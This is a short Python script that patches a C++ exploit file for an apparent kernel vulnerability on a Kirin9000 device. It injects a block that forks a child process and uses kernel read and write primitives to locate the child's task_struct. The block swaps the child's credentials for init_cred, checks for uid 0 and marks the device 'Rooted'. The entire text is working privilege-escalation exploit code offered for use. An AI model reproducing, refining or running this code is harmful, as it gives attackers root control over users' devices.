#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""GLK_L5_PROXY: fork a fresh child at L5 time so it becomes the tail of the task
list, then derive its task_struct with one 4-byte read (low half of
init_task.tasks.prev, high half borrowed from perf's leak), swap its cred, verify
through /proc/<pid>/status (free) and finally zero its pid.

Three writes per attempt instead of the 4-6 the list walk needed, and the verify
costs nothing because /proc status is readable for our own child.
"""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

ANCHOR = '            uintptr_t l5_store_target ='
assert ANCHOR in s

BLOCK = '''            /* Fresh-proxy variant: fork at L5 time so our child is the newest
             * task, i.e. init_task.tasks.prev - 0x538 is exactly it.  One read
             * (low half; high half borrowed from perf's leak) + two writes. */
            if (std::getenv("GLK_L5_PROXY") != nullptr && !l5_oracle) {
                const pid_t px = fork();
                if (px == 0) {
                    for (;;) pause();
                }
                if (px > 0) {
                    const uintptr_t it = ghostlock::profile::slide_init_task();
                    const uint32_t lo = kread32(it + 0x540);
                    pr_info("L5 proxy: pid=%d tail_lo=0x%08x\\n", px, lo);
                    uintptr_t cand = 0;
                    if (lo != 0xffffffffU) {
                        cand = ((child_task & ~static_cast<uintptr_t>(0xffffffffULL)) | lo) - 0x538;
                        pr_info("L5 proxy: candidate task=0x%016zx\\n",
                                static_cast<size_t>(cand));
                    }
                    if (cand != 0 && (cand >> 40) == 0xffffffULL) {
                        const bool cred_ok2 = l5_write(
                            cand + ghostlock::profile::task_cred_off(),
                            session.addresses.data_alias(
                                session.addresses.init_cred_image_addr()),
                            "L5 proxy: cred=init_cred");
                        uint32_t uid_now = 0xffffffffU;
                        if (cred_ok2) {
                            char sp[64];
                            (void) snprintf(sp, sizeof(sp), "/proc/%d/status", px);
                            char buf[1024] = {0};
                            const int fd = open(sp, O_RDONLY | O_CLOEXEC);
                            if (fd >= 0) {
                                const ssize_t got = read(fd, buf, sizeof(buf) - 1);
                                close(fd);
                                const char *u = (got > 0) ? strstr(buf, "\\nUid:") : nullptr;
                                if (u != nullptr) uid_now = static_cast<uint32_t>(
                                    strtoul(u + 5, nullptr, 10));
                            }
                        }
                        pr_info("L5 proxy: cred_ok=%d uid_now=%u\\n",
                                static_cast<int>(cred_ok2), uid_now);
                        if (uid_now == 0) {
                            pr_success("L5 proxy: CHILD IS uid 0 AND ALIVE\\n");
                            (void) l5_write(cand + ghostlock::profile::task_pid_off(),
                                            static_cast<uintptr_t>(0xffffff8000000000ULL),
                                            "L5 proxy: pid0");
                            chain.ever_rooted = 1;
                            return VictimRound::Rooted;
                        }
                    }
                }
            }

'''

s = s.replace(ANCHOR, BLOCK + ANCHOR, 1)
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('GLK_L5_PROXY added')
